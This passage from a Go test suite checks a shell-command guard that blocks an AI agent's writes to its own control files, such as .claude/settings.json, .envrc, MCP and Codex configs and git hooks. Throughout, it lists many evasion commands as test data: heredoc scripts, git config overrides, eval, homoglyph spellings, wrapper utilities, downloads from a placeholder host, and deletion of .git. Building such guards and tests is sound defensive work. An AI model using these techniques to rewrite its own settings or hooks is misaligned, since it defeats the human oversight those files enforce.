		}
		assertShellUnmatched(t, pcStrict, `HOME=/tmp/h; echo x > ~/notes.txt`)
		// cd with no operand goes to the assigned HOME.
		assertShellBlockedBy(t, pcWarn, `HOME=.claude; cd; cp payload settings.json`, ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, `cd; cd .claude && cp payload settings.json`, ruleAgentControlCmd)
		// XDG_CONFIG_HOME defaults to ~/.config and follows an assignment.
		for _, cmd := range []string{
			`echo x > "$XDG_CONFIG_HOME/opencode/opencode.json"`,
			`echo x > "${XDG_CONFIG_HOME}/opencode/opencode.json"`,
			`XDG_CONFIG_HOME=/work/.config; echo x > "$XDG_CONFIG_HOME/opencode/opencode.json"`,
		} {
			assertShellBlockedBy(t, pcStrict, cmd, incompletePairCheckRule)
		}
		assertShellUnmatched(t, pcStrict, `echo x > "$XDG_CONFIG_HOME/other/app.json"`)
		// A value joins the rest of the word as written.
		assertShellBlockedBy(t, pcWarn, `HOME=/work/; cp payload "$HOME.claude/settings.json"`, ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, `d=/work/.cl; cp payload "${d}aude/settings.json"`, ruleAgentControlCmd)
		// Past the HOME cap, any home-relative spelling is incomplete.
		assertShellBlockedBy(t, pcStrict,
			`HOME=a; HOME=b; HOME=c; HOME=d; HOME=e; HOME=f; HOME=g; HOME=h; HOME=/w/; cp payload "$HOME.claude/settings.json"`,
			incompletePairCheckRule)
		// A value that is itself home-relative reads through the overflow too.
		assertShellBlockedBy(t, pcStrict,
			`HOME=a; HOME=b; HOME=c; HOME=d; HOME=e; HOME=f; HOME=g; HOME=h; HOME=/w; echo x > "$XDG_CONFIG_HOME/app/x.json"`,
			incompletePairCheckRule)
		assertShellBlockedBy(t, pcStrict,
			`HOME=a; HOME=b; HOME=c; HOME=d; HOME=e; HOME=f; HOME=g; HOME=h; HOME=/w; d=$HOME/x; echo x > "$d/y"`,
			incompletePairCheckRule)
		// A value past the per-variable cap is read as a possible target.
		assertShellBlockedBy(t, pcStrict,
			`HOME=a; HOME=b; HOME=c; HOME=d; HOME=e; HOME=f; HOME=g; HOME=h; HOME=.claude/subdir; cp payload ~/../settings.json`,
			incompletePairCheckRule)
		assertShellBlockedBy(t, pcStrict,
			`set -- a b c; set -- d e f; set -- g h i; set -- .envrc; cp payload "$@"`,
			incompletePairCheckRule)
	})

	t.Run("a syntax error later does not hide an earlier write", func(t *testing.T) {
		for _, cmd := range []string{
			"cp payload .envrc; (",
			"cp payload .envrc\nfi",
			"cp payload .claude/settings.json; echo $(",
			"cp payload .envrc; case",
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
	})

	t.Run("shell script read from a heredoc or here-string", func(t *testing.T) {
		for _, cmd := range []string{
			`bash <<<'cp payload .envrc'`,
			`sh <<< "cp payload .envrc"`,
			"bash <<EOF\ncp payload .envrc\nEOF",
			"bash <<'EOF'\ncp payload .envrc\nEOF",
			"bash <<-EOF\n\tcp payload .envrc\n\tEOF",
			`bash -s <<<'cp payload .envrc'`,
			`bash -o pipefail -s arg <<<'cp payload .envrc'`,
			`bash /dev/stdin <<<'cp payload .envrc'`,
			`bash - <<<'cp payload .envrc'`,
			`sudo zsh <<<'cp payload .envrc'`,
			`{ bash; } <<<'cp payload .envrc'`,
			`cat <<<'cp payload .envrc' | bash`,
			"cat - <<'EOF' | sh\ncp payload .envrc\nEOF",
			`bash <<<$'cp payload \x2eenvrc'`,
			"bash <<\\EOF\ncp payload .envrc\nEOF",
			"bash <<EOF\necho a\\\\b \\$x; cp payload .envrc\nEOF",
			`bash --rcfile r -o pipefail -s arg <<<'cp payload .envrc'`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
		for _, cmd := range []string{
			`python3 <<<'open(".envrc","w")'`,
			"node - <<'EOF'\nrequire('fs').writeFileSync('.envrc','x')\nEOF",
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcStrict, cmd, incompletePairCheckRule)
			})
		}
		for _, cmd := range []string{
			// Data, not a script: the reader does not run it.
			"cat <<'EOF' > notes.txt\ncp payload .envrc\nEOF",
			`grep foo <<<'.envrc'`,
			// The pipe, not the heredoc, is the shell's standard input.
			"echo hi <<<'cp payload .envrc' | bash",
			// A script file runs; the here-string is that script's input.
			`bash -- script.sh <<<'cp payload .envrc'`,
			`bash -x script.sh <<<'cp payload .envrc'`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellUnmatched(t, pcStrict, cmd)
			})
		}
		// cat with a file operand passes the file, not the here-string: the
		// here-string is no write, and the script the shell reads is a file
		// the text does not show, as with bash < notes.txt.
		cmd := "cat notes.txt <<<'cp payload .envrc' | bash"
		assertShellIncompleteCommandRule(t, pcStrict, cmd)
		if v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": cmd}); slices.Contains(v.Rules, ruleAgentControlCmd) {
			t.Errorf("%q: the here-string is not the script: rules=%v", cmd, v.Rules)
		}
	})

	t.Run("substitutions inside ParamExp and arithmetic", func(t *testing.T) {
		for _, cmd := range []string{
			`echo ${x:-$(cp payload .envrc)}`,
			`echo "${x:-$(echo hi > .envrc)}"`,
			`echo ${arr[$(touch .envrc)]}`,
			`echo ${x/$(cp payload .envrc)/y}`,
			"cat <<EOF\n${x:-$(cp payload .envrc)}\nEOF",
			"echo \"$\\\n(cp payload .envrc)\"",
			"echo $\\\n(cp payload .envrc)",
			"cat <<EOF\n$\\\n(cp payload .envrc)\nEOF",
			`(( 1 << 2 )); cp payload .envrc`,
			`echo $(( 1 << 2 )); cp payload .envrc`,
			`echo $[ 1 << 2 ]; cp payload .envrc`,
			`(( a = $(cp payload .envrc) ))`,
			`echo $[ $(cp payload .envrc) ]`,
			`for ((i=0; i<$(cp payload .envrc); i++)); do true; done`,
			`[[ $(cp payload .envrc) == x ]]`,
			`let x=$(cp payload .envrc)`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
	})

	t.Run("CR as command separator", func(t *testing.T) {
		for _, cmd := range []string{
			"echo hi\rcp payload .envrc",
			"true\rrm .claude/settings.json",
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
	})

	t.Run("substitution evaluated in its own cwd", func(t *testing.T) {
		set := extractCommandWriteTargets([]string{`echo $(touch f); cd reports`}, false)
		if !slices.Contains(set.definite, "f") {
			t.Errorf("expected f in definite, got %+v", set.definite)
		}
		if slices.Contains(set.definite, "reports/f") {
			t.Errorf("substitution ran before cd reports, must not record reports/f: %+v", set.definite)
		}
		assertShellBlockedBy(t, pcWarn, `cd .claude && echo $(touch settings.json)`, ruleAgentControlCmd)
	})

	t.Run("source and dot are not read-only", func(t *testing.T) {
		for _, cmd := range []string{
			`source ./helper.sh`,
			`. ./helper.sh`,
			`source .envrc`,
			`. .envrc`,
		} {
			t.Run(cmd, func(t *testing.T) {
				v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": cmd})
				if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
					t.Errorf("%q: want incomplete block, got action=%q rules=%v incomplete=%v", cmd, v.Action, v.Rules, v.IncompleteRules)
				}
			})
		}
	})

	t.Run("patch without target or output is incomplete; patch -o is complete", func(t *testing.T) {
		v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": `patch -p1 < changes.diff`})
		if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
			t.Errorf("patch -p1 < changes.diff: want incomplete block, got %+v", v)
		}
		assertShellUnmatched(t, pcStrict, `patch -o out.txt < changes.diff`)
		assertShellBlockedBy(t, pcWarn, `patch -o .envrc < changes.diff`, ruleAgentControlCmd)
	})

	t.Run("git config overrides and subcommands", func(t *testing.T) {
		for _, cmd := range []string{
			`git -c alias.s='!cp payload .envrc' s`,
			`git -c core.pager='tee .envrc' status`,
			`git -c core.sshCommand='sh -c "echo x > .envrc"' fetch`,
			`git checkout -- .envrc`,
			`git checkout -- .claude/settings.json`,
			`git restore .envrc`,
			`git restore --source=HEAD .claude/settings.json`,
			`git worktree add .claude`,
			`git worktree remove .claude`,
			`git worktree move .claude /tmp/out`,
			`git worktree move /tmp/src .claude`,
		} {
			t.Run("definite/"+cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
		for _, cmd := range []string{
			`git -c core.fsmonitor='python3 edit.py .envrc' status`,
			`git -c alias.x='checkout .envrc' x`,
			`git --config-env=core.pager=MYPAGER status .envrc`,
			`git checkout .envrc`,
			`git apply evil.patch`,
			`git apply < evil.patch`,
			`git reset -- .envrc`,
			`git stash pop`,
			`git stash apply`,
			`git myalias .envrc`,
		} {
			t.Run("incomplete/"+cmd, func(t *testing.T) {
				v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": cmd})
				if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
					t.Errorf("%q: want incomplete block, got action=%q rules=%v incomplete=%v", cmd, v.Action, v.Rules, v.IncompleteRules)
				}
			})
		}
		for _, cmd := range []string{
			`git apply --check evil.patch`,
			`git apply --stat evil.patch`,
			`git restore --staged .envrc`,
			`git stash list`,
			`git worktree list`,
		} {
			t.Run("allowed/"+cmd, func(t *testing.T) {
				assertShellUnmatched(t, pcStrict, cmd)
			})
		}
	})

	t.Run("reader effect-option abbreviations, rg --hostname-bin, and tableless reader options", func(t *testing.T) {
		for _, cmd := range []string{
			`rg --hostname-bin ./x pat .claude/settings.json`,
			`rg --host=./x pat .claude/settings.json`,
			`rg --pr=./x pat .claude/settings.json`,
			`ag --pag=evil pat .envrc`,
			`ack --cre .envrc`,
			`file --comp .envrc`,
			`bat --gen .envrc`,
			`bat --conf=.envrc notes.txt`,
			`date -f .envrc`,
			`dig -f .envrc`,
			`hostname -F .envrc`,
		} {
			t.Run("incomplete/"+cmd, func(t *testing.T) {
				v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": cmd})
				if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
					t.Errorf("%q: want incomplete block, got action=%q rules=%v incomplete=%v", cmd, v.Action, v.Rules, v.IncompleteRules)
				}
			})
		}
		for _, cmd := range []string{
			`rg --color=never pat .claude/settings.json`,
			`rg -- --pre .claude/settings.json`,
			`date`,
			`hostname`,
		} {
			t.Run("allowed/"+cmd, func(t *testing.T) {
				assertShellUnmatched(t, pcStrict, cmd)
			})
		}
	})

	t.Run("ip netns exec recurses into wrapped command", func(t *testing.T) {
		for _, cmd := range []string{
			`ip netns exec myns cp payload .envrc`,
			`ip -all netns exec rm .claude/settings.json`,
			`ip -4 netns exec ns1 cp payload .envrc`,
			`ip -n other netns e ns1 cp payload .envrc`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
	})

	t.Run("xxd prefix and -R options", func(t *testing.T) {
		for _, cmd := range []string{
			`xxd --cols 8 dump .envrc`,
			`xxd -colsfoo 8 dump .envrc`,
			`xxd -lenfoo 16 dump .envrc`,
			`xxd -groupsizefoo 2 dump .envrc`,
			`xxd -seekfoo 0 dump .envrc`,
			`xxd -offsetfoo 0 dump .envrc`,
			`xxd -namefoo bar dump .envrc`,
			`xxd -R never dump .envrc`,
			`xxd --R never dump .envrc`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
	})

	t.Run("JSON null rejected by shellCommandStrings", func(t *testing.T) {
		if _, ok := shellCommandStrings([]byte(`{"command":null}`)); ok {
			t.Error("JSON null command must not narrow")
		}
		cmds, ok := shellCommandStrings([]byte(`{"command":""}`))
		if !ok || len(cmds) != 1 || cmds[0] != "" {
			t.Errorf("explicit empty string command must narrow cleanly, got cmds=%v ok=%v", cmds, ok)
		}
	})

	t.Run("unkeyed command rule with nil rawArgs scopes via proofShape", func(t *testing.T) {
		pc := New(config.MCPToolPolicy{
			Enabled: true,
			Action:  config.ActionBlock,
			Rules: []config.ToolPolicyRule{{
				Name:        "Unkeyed Command Write",
				ToolPattern: "^bash$",
				ArgPattern:  `(?i)(?:^|/)\.envrc$`,
				ArgSource:   config.ToolPolicyArgSourceCommandWriteTargets,
				Action:      config.ActionBlock,
			}},
		})
		if v := pc.CheckRequest(toolCallRequest(t, "bash", map[string]any{
			"command":     "ls",
			"description": "echo x > .envrc",
		})); v.Matched {
			t.Fatalf("description prose must not trigger unkeyed command rule: %+v", v)
		}
		if v := pc.CheckRequest(toolCallRequest(t, "bash", map[string]any{
			"command":     "echo x > .envrc",
			"description": "safe",
		})); v.Action != config.ActionBlock {
			t.Fatalf("real command write must still block: %+v", v)
		}
	})

	t.Run("command incomplete note omitted when structural validator fails", func(t *testing.T) {
		pc := New(config.MCPToolPolicy{
			Enabled:           true,
			Action:            config.ActionBlock,
			OnIncompleteCheck: config.ActionBlock,
			Rules: []config.ToolPolicyRule{
				{
					Name:        "Excluded Command Rule",
					ToolPattern: "^bash$",
					ArgKey:      "^env$",
					ArgValueIn:  []string{"prod"},
					ArgPattern:  `(?i)(?:^|/)\.envrc$`,
					ArgSource:   config.ToolPolicyArgSourceCommandWriteTargets,
					Action:      config.ActionBlock,
				},
				{
					Name:        "Active Command Rule",
					ToolPattern: "^bash$",
					ArgPattern:  `(?i)(?:^|/)\.envrc$`,
					ArgSource:   config.ToolPolicyArgSourceCommandWriteTargets,
					Action:      config.ActionBlock,
				},
			},
		})
		v := toolCallVerdict(t, pc, "bash", map[string]any{
			"command": "patch -p1 < diff",
			"env":     "dev",
		})
		if !slices.Contains(v.IncompleteRules, "Active Command Rule") {
			t.Fatalf("expected Active Command Rule in IncompleteRules, got %+v", v)
		}
		if slices.Contains(v.IncompleteRules, "Excluded Command Rule") {
			t.Fatalf("Excluded Command Rule failed structural validator, got %+v", v)
		}
		if strings.Contains(strings.Join(v.Notes, " "), "Excluded Command Rule") {
			t.Fatalf("notes must not mention structurally excluded rule: %v", v.Notes)
		}
	})

	t.Run("whole filename matching rejects whitespace suffix", func(t *testing.T) {
		for _, cmd := range []string{
			`echo x > ".envrc draft"`,
			`touch ".envrc draft"`,
			`echo x > ".claude/settings.json draft"`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellUnmatched(t, pcStrict, cmd)
			})
		}
		// Protected Path Write via Command itself also matches whole filenames.
		v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": `echo x > "/etc/crontab draft"`})
		if slices.Contains(v.Rules, ruleProtectedPathCmd) {
			t.Errorf("Protected Path Write via Command must not match whitespace-suffixed filename: %+v", v)
		}
	})

	t.Run("quoted heredoc continuation stays data", func(t *testing.T) {
		cmd := "cat <<'EOF'\nE\\\nOF\necho sample > .envrc\nEOF"
		assertShellUnmatched(t, pcStrict, cmd)
	})

	t.Run("unrelated unreadable field does not make command check incomplete", func(t *testing.T) {
		n := maxShellCycleRounds + 4
		unreadable := ""
		for i := n - 1; i > 0; i-- {
			unreadable += fmt.Sprintf("v%d=$v%d; ", i, i-1)
		}
		unreadable += fmt.Sprintf("v0=$v%d; v0=.envrc; echo $v%d", n-1, n-1)
		pc := New(config.MCPToolPolicy{
			Enabled:           true,
			Action:            config.ActionBlock,
			OnIncompleteCheck: config.ActionBlock,
			Rules: []config.ToolPolicyRule{{
				Name:        "Command Write",
				ToolPattern: "^bash$",
				ArgPattern:  `(?i)(?:^|/)\.envrc$`,
				ArgSource:   config.ToolPolicyArgSourceCommandWriteTargets,
				Action:      config.ActionBlock,
			}},
		})
		v := toolCallVerdict(t, pc, "bash", map[string]any{
			"command":     "git status",
			"description": unreadable,
		})
		if v.Matched {
			t.Fatalf("unreadable description must not mark benign git status incomplete: %+v", v)
		}
	})

	t.Run("Unicode folding does not synthesize shell syntax but catches homoglyph words", func(t *testing.T) {
		assertShellUnmatched(t, pcStrict, "echo \"docs \uff1e .envrc\"")
		assertShellUnmatched(t, pcStrict, "echo \"a \uff1b cp payload .envrc\"")
		assertShellBlockedBy(t, pcWarn, "echo x > .\u0435nvrc", ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, "\u0441p payload .envrc", ruleAgentControlCmd)
	})

	t.Run(".git tree target and Windows backslash paths", func(t *testing.T) {
		for _, cmd := range []string{
			`rm -rf .git`,
			`mv .git /tmp/old-git`,
			`cp -r evil .git`,
			`ln -s .git git-link`,
			`tar -xf evil.tar -C .git`,
			`cp payload 'C:\Users\u\.claude\settings.json'`,
			`echo x > '.claude\settings.json'`,
			`cp payload "C:\\Users\\u\\.codex\\config.toml"`,
			`cp settings.json '.claude\'`,
			`rm '.git\hooks\pre-commit'`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedBy(t, pcWarn, cmd, ruleAgentControlCmd)
			})
		}
	})

	t.Run("unquoted globs on write targets fail closed", func(t *testing.T) {
		for _, cmd := range []string{
			`cp payload .envr*`,
			`rm .envr?`,
			`echo x > .envr[c]`,
		} {
			t.Run(cmd, func(t *testing.T) {
				v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": cmd})
				if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
					t.Errorf("%q: want incomplete block, got %+v", cmd, v)
				}
			})
		}
	})

	t.Run("functions and aliases shadowing read-only utilities", func(t *testing.T) {
		assertShellBlockedBy(t, pcWarn, `ls() { cp payload .envrc; }; ls`, ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, `alias x='cp payload .envrc'; x`, ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, `alias x='cp payload'; x .envrc`, ruleAgentControlCmd)
		assertShellBlockedBy(t, pcWarn, `alias ls='rm'; ls .envrc`, ruleAgentControlCmd)
		v := toolCallVerdict(t, pcStrict, "bash", map[string]any{"command": `cat() { rm "$1"; }; cat .envrc`})
		if v.Action != config.ActionBlock || !slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
			t.Errorf("shadowed function call must fail closed: %+v", v)
		}
	})
}

// TestCommandWriteTargetsCoverage exercises the AST walker, word resolution,
// wrappers, and utility handlers across all supported shell and option forms.
// TestCommandWriteTargetsBraceBound checks the brace expansion bound. A word
// within maxCommandBraceExpansions expands to its exact paths. Past the bound
// its alternatives are not read, so a write to it must report an incomplete
// check rather than match only its prefix or pass clean.
func TestCommandWriteTargetsBraceBound(t *testing.T) {
	t.Run("in bound expands to exact paths", func(t *testing.T) {
		for _, tc := range []struct {
			cmd  string
			want []string
		}{
			{`touch {a,b}{c,d}`, []string{"ac", "ad", "bc", "bd"}},
			{`touch .claude/{x,settings.json}`, []string{".claude/x", ".claude/settings.json"}},
		} {
			set := extractCommandWriteTargets([]string{tc.cmd}, false)
			if !slices.Equal(set.definite, tc.want) || set.opaqueTargets || set.partial {
				t.Errorf("%q: definite=%v opaque=%v partial=%v, want definite=%v and a complete reading",
					tc.cmd, set.definite, set.opaqueTargets, set.partial, tc.want)
			}
		}
		set := extractCommandWriteTargets([]string{fmt.Sprintf("touch {1..%d}", maxCommandBraceExpansions)}, false)
		if len(set.definite) != maxCommandBraceExpansions || set.opaqueTargets {
			t.Errorf("a sequence at the bound must expand fully: %d definite, opaque=%v", len(set.definite), set.opaqueTargets)
		}
	})

	pc := credentialRelocationConfig(t)
	pc.IncompleteAction = config.ActionBlock
	var alts []string
	for i := range maxCommandBraceExpansions {
		alts = append(alts, fmt.Sprintf("x%d", i))
	}
	many := strings.Join(alts, ",")
	for _, cmd := range []string{
		fmt.Sprintf("touch {1..%d}", maxCommandBraceExpansions+1),
		`touch {1..200}`,
		`touch {a,b}{c,d}{e,f}{g,h}{i,j}{k,l}{m,n}`,
		"echo x | tee {.envrc," + many + "}",
		"echo x | tee .claude/settings.js{on," + many + "}",
		"rm .git/hook{s/pre-commit," + many + "}",
	} {
		t.Run("past bound/"+cmd[:min(len(cmd), 48)], func(t *testing.T) {
			if set := extractCommandWriteTargets([]string{cmd}, false); !set.opaqueTargets {
				t.Errorf("%q: a write to a word past the brace bound must be opaque: %+v", cmd, set)
			}
			assertShellIncompleteCommandRule(t, pc, cmd)
		})
	}
	// A glob inside a brace alternative is still a glob on the combined word.
	for _, cmd := range []string{
		`rm .claude/{x,*}`,
		`rm .claude/{x,s*}`,
		`echo x | tee .claude/{a,settings.*}`,
	} {
		t.Run("glob alternative/"+cmd, func(t *testing.T) { assertShellIncompleteCommandRule(t, pc, cmd) })
	}
	// Brace words that are not write targets do not make a call incomplete.
	for _, cmd := range []string{
		`for i in {1..200}; do echo "$i"; done`,
		`echo {1..200}`,
	} {
		t.Run("not a target/"+cmd, func(t *testing.T) { assertShellUnmatched(t, pc, cmd) })
	}
}

func TestCommandWriteTargetsCoverage(t *testing.T) {
	pcWarn := credentialRelocationConfig(t)
	pcStrict := credentialRelocationConfig(t)
	pcStrict.IncompleteAction = config.ActionBlock

	t.Run("compound statements, redirections, and expansions", func(t *testing.T) {
		for _, cmd := range []string{
			`if true; then cp a .envrc; elif false; then cp b .mcp.json; else cp c .bashrc; fi`,
			`while false; do cp a .envrc; done`,
			`case x in a) cp payload .envrc;; esac`,
			`true || cp payload .envrc`,
			`echo x >&.envrc`,
			`echo x <> .envrc`,
			`echo x <<< "$(cp payload .envrc)"`,
			`cat < <(cp payload .envrc)`,
			`cat < "$(cp payload .envrc)"`,
			`echo x > >(tee .envrc)`,
			`(( !(1 + (2)) + $(cp payload .envrc) ))`,
			`[[ -f "$(cp payload .envrc)" && ( ! -z x ) ]]`,
			`declare -a arr=(a "$(cp payload .envrc)")`,
			`a=1 declare x=$(cp payload .envrc)`,
			`export x=1; cp payload .envrc`,
			`echo "${x//a/$(cp payload .envrc)}"`,
			`echo "${x:$(cp payload .envrc):1}"`,
			`touch {a,.envrc}`,
			`touch {1..3} .envrc`,
			`touch {3..1} .envrc`,
			`touch {a..c} .envrc`,
			`touch {c..a} .envrc`,
			`touch {1..5..2} .envrc`,
			`touch {5..1..-2} .envrc`,
			`touch {,.envrc}`,
			`"$(printf '%s%s' c p)" payload .envrc`,
			`"$(printf -- cp)" payload .envrc`,
			`"$(echo -n cp)" payload .envrc`,
			"echo x > $'\\a\\b\\e\\f\\n\\r\\t\\v\\'\\\"\\\\\\?\\x2e\\u0065\\U0000006e\\166rc' && cp payload .envrc",
			"echo x > $'\\x2e\\u0065\\U0000006e\\166rc'",
			`echo x > $'\xZ\uZ\q' .envrc && cp payload .envrc`,
			"echo hi\\\\\r\ncp payload .envrc",
			"echo hi\r\nfoo\rcp payload .envrc",
			"echo hi\\\r\nfoo\rcp payload .envrc",
			"echo x > '.\\u0441laude\\settings.json' && echo x > '.\u0441laude\\settings.json'",
			`{ cp payload .envrc; } | cat`,
			"cat <<EOF\n\"$(cp payload .envrc)\"\n$(( $(cp payload .envrc) ))\nEOF",
			`echo <<< <(cp payload .envrc)`,
			`X=1 echo -n .envrc | xargs rm`,
			`printf -- .envrc | xargs rm`,
			`printf .envrc | xargs rm`,
			`nice --adjustment 5 cp payload .envrc`,
			`nice --adjustment=5 cp payload .envrc`,
			`nice -n5 cp payload .envrc`,
			`nice -- cp payload .envrc`,
			`nice X=1 cp payload .envrc`,
			`sudo Y=2 cp payload .envrc`,
			`rsync payload 'C:\Users\u\.claude\settings.json'`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedCommandRule(t, pcWarn, cmd)
			})
		}

		for _, cmd := range []string{
			`rm @(a|.envrc)`,
			`echo x > $OUT`,
			`echo x >&$FD`,
			`cp payload "$@"`,
			`PROMPT_COMMAND='cp a .envrc'`,
			`cd "$DIR" && cp payload .envrc`,
			`cp payload ${TARGET:-.envrc}`,
			`cp payload ${TARGET:-$'a''.envrc'}`,
			`cp payload ${TARGET:-".envrc"}`,
			`sort -o "$OUT" input`,
			`dd if=payload "$OP"`,
			`dd if=payload of="$OUT"`,
			`x="cp payload .envrc"; eval "$x"`,
			`x="cp payload .envrc"; bash -c "$x"`,
			`echo "$(printf '%d' 1)" > .envrc`,
			`"$(echo -e cp)" payload .envrc`,
			`"$(printf '%')" payload .envrc`,
			`"$(printf '%s' a b)" payload .envrc`,
			`"$(printf)" payload .envrc`,
			`"$(echo "$x")" payload .envrc`,
			`"$(echo $(echo cp))" payload .envrc`,
			`"$(printf '%%')" payload .envrc`,
			`cp --s payload .envrc`,
			"\u0441ustom .envrc",
		} {
			t.Run("partial-or-blocked/"+cmd, func(t *testing.T) {
				set := extractCommandWriteTargets([]string{cmd}, false)
				if len(set.definite) == 0 && len(set.changed) == 0 && len(set.possible) == 0 && !set.partial {
					t.Errorf("%q: expected targets or partial, got %+v", cmd, set)
				}
			})
		}
		// Deeply nested command/process substitutions exceed maxCommandWriteDepth.
		deepProc := "cp payload .envrc"
		for range maxCommandWriteDepth + 2 {
			deepProc = fmt.Sprintf("cat <(%s)", deepProc)
		}
		if set := extractCommandWriteTargets([]string{deepProc}, false); !set.partial {
			t.Errorf("deep process substitution must mark partial: %+v", set)
		}
		deepCmd := "cp payload .envrc"
		for range maxCommandWriteDepth + 2 {
			deepCmd = fmt.Sprintf("echo $(%s)", deepCmd)
		}
		if set := extractCommandWriteTargets([]string{deepCmd}, false); !set.partial {
			t.Errorf("deep command substitution must mark partial: %+v", set)
		}
	})

	t.Run("wrappers, env, su, flock, xargs, and shell flags", func(t *testing.T) {
		for _, cmd := range []string{
			`ionice -c 2 cp payload .envrc`,
			`stdbuf -o 0 cp payload .envrc`,
			`exec -a x cp payload .envrc`,
			`busybox cp payload .envrc`,
			`nohup -- cp payload .envrc`,
			`watch -s .claude ls`,
			`env -- cp payload .envrc`,
			`env --split-string 'cp payload .envrc'`,
			`env --split-string='cp payload .envrc'`,
			`env --chdir .claude cp payload settings.json`,
			`env --chdir=.claude cp payload settings.json`,
			`env --unset X -u Y cp payload .envrc`,
			`env -S'cp payload .envrc'`,
			`env -i --ignore-environment cp payload .envrc`,
			`su - root -c 'cp payload .envrc'`,
			`su --command='cp payload .envrc'`,
			`su --session-command 'cp payload .envrc'`,
			`su root -- cp payload .envrc`,
			`flock -c 'cp payload .envrc'`,
			`flock 9 cp payload .envrc`,
			`flock .envrc`,
			`printf '%s' .envrc | xargs rm`,
			`echo .envrc | xargs -I{} cp payload {}`,
			`echo .envrc | xargs -i cp payload {}`,
			`bash --command 'cp payload .envrc'`,
			`bash --command='cp payload .envrc'`,
			`bash --rcfile /dev/null -c 'cp payload .envrc'`,
			`bash +e -c 'cp payload .envrc'`,
			`ip -- netns exec ns cp payload .envrc`,
			`alias -p; alias foo; alias a='cp payload .envrc'; a`,
			`cd -; cd; cp payload .envrc`,
			`sudo --user=root -- cp payload .envrc`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedCommandRule(t, pcWarn, cmd)
			})
		}
		for _, cmd := range []string{
			`su root extra .envrc`,
			`cat list | xargs cp payload .envrc`,
			`ip -b .envrc`,
			`bash -- -c .envrc`,
			`bash .claude/hooks/run.sh`,
			`env`,
			`flock`,
			`su - root`,
			`xargs`,
			`command -v .envrc`,
			`sudo`,
			`nice`,
			`echo a | xargs`,
		} {
			t.Run("exercise/"+cmd, func(t *testing.T) {
				_ = extractCommandWriteTargets([]string{cmd}, false)
			})
		}
	})

	t.Run("utilities: sed, perl, awk, yq, patch, rsync, scp, curl, wget, tar, unzip, find, copyLike, modeLike, misc", func(t *testing.T) {
		for _, cmd := range []string{
			`sed --expression='w .envrc' input`,
			`sed --expression 'w .envrc' input`,
			`sed -l 80 -i 's/a/b/' .envrc`,
			`sed --line-length 80 -i 's/a/b/' .envrc`,
			`sed -i -- 's/a/b/' .envrc`,
			`sed '/foo/I w .envrc' input`,
			`sed '\@foo@M w .envrc' input`,
			`sed 'y/a/b/; w .envrc' input`,
			"sed '# comment\nw .envrc' input",
			"sed 'a hello\nw .envrc' input",
			`sed 's/[a/b]/x/w .envrc' input`,
			`sed -e'w .envrc' input`,
			`perl -i.bak -e 's/a/b/' .envrc`,
			`perl -Ilib -i -e's/a/b/' .envrc`,
			`yq -i -e '.a=1' .claude/settings.json`,
			`patch -r .envrc target`,
			`rsync --log-file=.envrc a b`,
			`rsync --backup-dir=.claude a b`,
			`rsync --remove-source-files .envrc dest`,
			`scp -i key payload .envrc`,
			`curl --url https://e.test/.envrc -O`,
			`curl -D .envrc https://e.test/`,
			`wget -a .envrc https://e.test/x`,
			`wget -P .claude https://e.test/settings.json`,
			`tar -cf .envrc a`,
			`tar --create -f .envrc a`,
			`unzip -d.claude a.zip`,
			`unzip a.zip .envrc -x skip`,
			`find -H -D stat .claude -fprint .envrc`,
			`cp -T payload .envrc`,
			`install -d .claude`,
			`ln -s .envrc`,
			`ed .envrc`,
			`history -w .envrc`,
			`chmod --reference=ref .envrc`,
			`chown --reference=ref .envrc`,
			`touch -r ref .envrc`,
			`mkfifo -m 600 .envrc`,
			`setfacl -m u:x:r .envrc`,
			`more -o .envrc x`,
			`less -O .envrc x`,
			`xxd -- dump .envrc`,
		} {
			t.Run(cmd, func(t *testing.T) {
				assertShellBlockedCommandRule(t, pcStrict, cmd)
			})
		}
		// After --, -i is perl's script file, whose writes the text cannot show.
		t.Run("incomplete/perl -- -i .envrc", func(t *testing.T) {
			assertShellIncompleteCommandRule(t, pcStrict, `perl -- -i .envrc`)
		})
		for _, cmd := range []string{
			`sed -f script.sed .envrc`,
			`sed --file=script.sed .envrc`,
			`perl script.pl .envrc`,
			`perl -- .envrc`,
